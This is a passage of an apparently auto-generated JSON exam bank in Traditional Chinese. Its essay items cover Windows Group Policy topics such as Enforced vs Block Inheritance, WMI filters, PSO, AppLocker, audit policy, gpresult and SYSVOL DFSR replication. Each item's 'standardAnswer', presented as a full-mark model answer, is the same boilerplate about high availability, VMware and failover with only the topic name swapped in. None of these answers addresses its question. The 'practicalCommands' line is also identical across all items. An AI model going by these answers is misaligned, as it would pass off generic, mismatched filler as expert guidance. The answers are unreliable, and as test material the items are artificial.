      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 群組原則 (LSDOU 繼承與衝突決策)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 群組原則 (LSDOU 繼承與衝突決策)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 322,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則 (Enforced 穿透封鎖繼承)",
      "stem": "在 GPO 管理中，當父層設定了「強制執行 (Enforced，舊稱 No Override)」，而子 OU 設定了「封鎖繼承 (Block Inheritance)」時，請說明兩者衝突時之最高優先權仲裁機制，並舉例說明企業資安管理層如何藉此保障全網核心安全基線不被基層規避。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 群組原則 (Enforced 穿透封鎖繼承)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 群組原則 (Enforced 穿透封鎖繼承) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 群組原則 (Enforced 穿透封鎖繼承)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 群組原則 (Enforced 穿透封鎖繼承)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 323,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 進階篩選 (WMI 篩選器實戰)",
      "stem": "說明 GPO WMI 篩選器 (WMI Filters) 之運作原理，並撰寫具體 WQL 查詢語法，實現：(1) 僅套用至 64 位元 Windows 11 企業版主機；(2) 僅套用至實體 RAM 大於 16GB 之電腦，說明如何利用 WMI 篩選器精準派發升級原則。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 進階篩選 (WMI 篩選器實戰)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 進階篩選 (WMI 篩選器實戰) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 進階篩選 (WMI 篩選器實戰)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 進階篩選 (WMI 篩選器實戰)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 324,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 背景刷新 (週期與時間差機制)",
      "stem": "已加入網域的 Windows 工作站預設每 90 分鐘在背景向 DC 索取最新 GPO。請說明微軟為何在刷新間隔中額外加入「0 至 30 分鐘之隨機時間漂移 (Random Offset / Jitter)」，以及維運工程師在端點手動強制刷新並輸出日誌之命令 (`gpupdate /force`)。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 背景刷新 (週期與時間差機制)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 背景刷新 (週期與時間差機制) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 背景刷新 (週期與時間差機制)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 背景刷新 (週期與時間差機制)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 325,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 密碼原則 (更細緻密碼 PSO 實踐)",
      "stem": "Active Directory 支援「更細緻的密碼原則 (FGPP / Password Settings Objects, PSO)」。請說明傳統 Default Domain Policy 單一密碼原則之局限、PSO 物件如何直接綁定特定安全性群組，以及其優先權 (Precedence) 衝突時之裁決規則。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 密碼原則 (更細緻密碼 PSO 實踐)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 密碼原則 (更細緻密碼 PSO 實踐) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 密碼原則 (更細緻密碼 PSO 實踐)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 密碼原則 (更細緻密碼 PSO 實踐)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 326,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 安全稽核 (進階稽核全網推播)",
      "stem": "為滿足 SOC 與 EDR 監控需要，請說明如何透過 GPO 配置【進階稽核原則設定】中的「行程建立 (Event ID 4688) 並納入命令行參數」與「登入事件 (Event ID 4624/4625)」，並說明為何應避免使用舊版一般稽核原則以防覆蓋衝突。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 安全稽核 (進階稽核全網推播)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 安全稽核 (進階稽核全網推播) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 安全稽核 (進階稽核全網推播)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 安全稽核 (進階稽核全網推播)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 327,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 軟體限制 (AppLocker 原則部署)",
      "stem": "說明在 GPO 部署 AppLocker 軟體白名單之完整前置要件：如何設定「Application Identity (AppIDSvc)」服務開機自動啟動、建立預設規則 (Default Rules) 避免作業系統自身無法開機，以及配置發行者 (Publisher) 規則之管理優勢。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 軟體限制 (AppLocker 原則部署)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 軟體限制 (AppLocker 原則部署) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 軟體限制 (AppLocker 原則部署)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 軟體限制 (AppLocker 原則部署)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 328,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 疑難排解 (gpresult 深入診斷)",
      "stem": "當終端電腦出現 GPO 未如預期生效時，請詳述維運人員如何使用 `gpresult /h C:\\report.html` 產出原則結果組 (RSoP) 報告、如何分析「入選 GPO (Winning GPO)」，以及如何判別 GPO 是否因安全性篩選或 WMI 篩選器不符而被拒絕 (Denied)。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 疑難排解 (gpresult 深入診斷)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 疑難排解 (gpresult 深入診斷) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 疑難排解 (gpresult 深入診斷)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 疑難排解 (gpresult 深入診斷)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 329,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 儲存與複寫 (SYSVOL DFSR 健康管理)",
      "stem": "Active Directory 網域控制站利用 SYSVOL 資料夾儲存 GPO 原則範本並透過 DFSR 協定同步。請說明 DFSR 複寫阻塞引發之 GPO 版本號碼不同步現象、使用 `repadmin /syncall` 與 `dfsrmig` 檢核複寫狀態，以及非授權還原 (Non-Authoritative Restore) 處置。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 儲存與複寫 (SYSVOL DFSR 健康管理)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 儲存與複寫 (SYSVOL DFSR 健康管理) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【GPO 儲存與複寫 (SYSVOL DFSR 健康管理)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：GPO 儲存與複寫 (SYSVOL DFSR 健康管理)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 330,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 備份管理 (GPMC 原生備份與 AGPM)",
      "stem": "資安加固規範要求任何 GPO 變更前必須留存備份。請說明在群組原則管理主控台 (GPMC) 中執行結構化 XML/GUID 備份與還原之步驟，並探討引進進階群組原則管理 (AGPM) 實現 GPO 簽入/簽出與審批工作流之效益。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 備份管理 (GPMC 原生備份與 AGPM)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 備份管理 (GPMC 原生備份與 AGPM) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
